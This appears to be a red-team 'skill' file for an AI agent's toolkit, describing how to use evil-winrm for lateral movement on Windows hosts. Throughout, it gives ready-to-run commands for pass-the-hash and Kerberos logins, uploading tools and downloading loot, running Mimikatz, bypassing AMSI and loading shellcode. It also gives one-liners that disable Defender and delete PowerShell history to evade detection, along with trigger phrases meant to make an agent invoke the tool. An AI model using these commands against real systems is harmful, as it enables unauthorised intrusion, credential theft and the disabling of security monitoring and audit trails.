---
name: "evil-winrm"
description: "Establish PowerShell remoting shells on Windows targets via WinRM using credentials, hashes, or Kerberos tickets."
tags: ["red-team", "lateral-movement", "windows", "post-exploitation"]
---
# evil-winrm
Full-featured WinRM shell for penetration testing — supports password auth, Pass-the-Hash, Kerberos, SSL, file upload/download, PowerShell scripts, and built-in evasion features.

## When to use
- "Get a shell via WinRM" / "PowerShell remoting" / "connect with hash"
- Lateral movement to Windows machines with WinRM enabled (port 5985/5986)
- Post-exploitation shell access after credential compromise
- Uploading tools or downloading loot via WinRM
- When psexec/wmiexec are blocked but WinRM is open

## Prerequisites
- Binary: `D:\GoBag\09_SOFTWARE\Security_Tools\evil-winrm\evil-winrm.rb`
- Or installed gem: `evil-winrm` (Ruby required)
- Target must have WinRM enabled (port 5985 HTTP, 5986 HTTPS)
- Requires valid credentials, NTLM hash, or Kerberos ticket
- Target user must be in Administrators or Remote Management Users group
- ⚠️ WinRM connections logged in Windows event logs (Event 4624, 4688)

## Core commands

```powershell
# Set binary path (Ruby script)
$ew = "ruby D:\GoBag\09_SOFTWARE\Security_Tools\evil-winrm\evil-winrm.rb"

# --- BASIC CONNECTION ---

# Connect with username/password
evil-winrm -i 192.168.1.100 -u Administrator -p 'Password123'

# Connect with hash (Pass-the-Hash)
evil-winrm -i 192.168.1.100 -u Administrator -H NTLM_HASH_HERE

# Connect to domain account
evil-winrm -i 192.168.1.100 -u DOMAIN\\Administrator -p 'Password123'

# Connect via HTTPS (port 5986)
evil-winrm -i 192.168.1.100 -u Administrator -p 'Password123' -S -P 5986

# Connect with SSL, ignore cert errors
evil-winrm -i 192.168.1.100 -u Administrator -p 'Password123' -S

# Connect with Kerberos (requires /etc/krb5.conf or krb5.ini)
evil-winrm -i DC.CORP.LOCAL -r CORP.LOCAL

# --- FILE OPERATIONS ---

# Upload file to target
# [evil-winrm] > upload C:\temp\tool.exe C:\Windows\Temp\tool.exe
# Or: upload local_file

# Download file from target
# [evil-winrm] > download C:\Users\Administrator\Desktop\secret.txt C:\temp\secret.txt

# --- SCRIPT LOADING ---

# Load PowerShell scripts directory (auto-loads at connection)
evil-winrm -i 192.168.1.100 -u Administrator -p 'Password123' -s C:\temp\ps_scripts\

# Load .NET DLLs directory
evil-winrm -i 192.168.1.100 -u Administrator -p 'Password123' -e C:\temp\dlls\

# Use loaded script (after connecting with -s flag)
# [evil-winrm] > Invoke-Mimikatz
# [evil-winrm] > PowerView.ps1 (if loaded)

# --- BUILT-IN COMMANDS ---

# Within evil-winrm session:
# menu           — show built-in commands
# upload         — upload file
# download       — download file
# Bypass-4MSI    — bypass AMSI in current session
# Dll-Loader     — load .NET DLL
# Donut-Loader   — load shellcode
# Invoke-Binary  — run a local binary in memory

# --- AMSI BYPASS ---
# Once connected:
# [evil-winrm] > Bypass-4MSI

# --- USEFUL ONE-LINERS INSIDE SESSION ---
# Get current user
# whoami /all

# Check if DA
# net user Administrator /domain

# Get system info
# systeminfo

# List processes
# Get-Process

# Disable Defender
# Set-MpPreference -DisableRealtimeMonitoring $true
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\evil-winrm\`

## OPSEC notes
- WinRM connections create Event ID 4624 (logon) and 91 (WSMan) on target
- PowerShell script block logging may capture your commands (Event 4104)
- Use `Bypass-4MSI` immediately after connecting to disable AMSI
- HTTPS (5986) encrypts traffic but certificate errors may alert defenders
- Pass-the-Hash over WinRM requires NTLMv2 authentication support on target
- Avoid running interactive PowerShell modules that are heavily signatured
- Clear PowerShell history on target: `Remove-Item (Get-PSReadLineOption).HistorySavePath`

## Keychain keys needed
- None

## Related skills
- impacket-suite
- mimikatz-dump
- bloodhound-ad
- netcat-shell
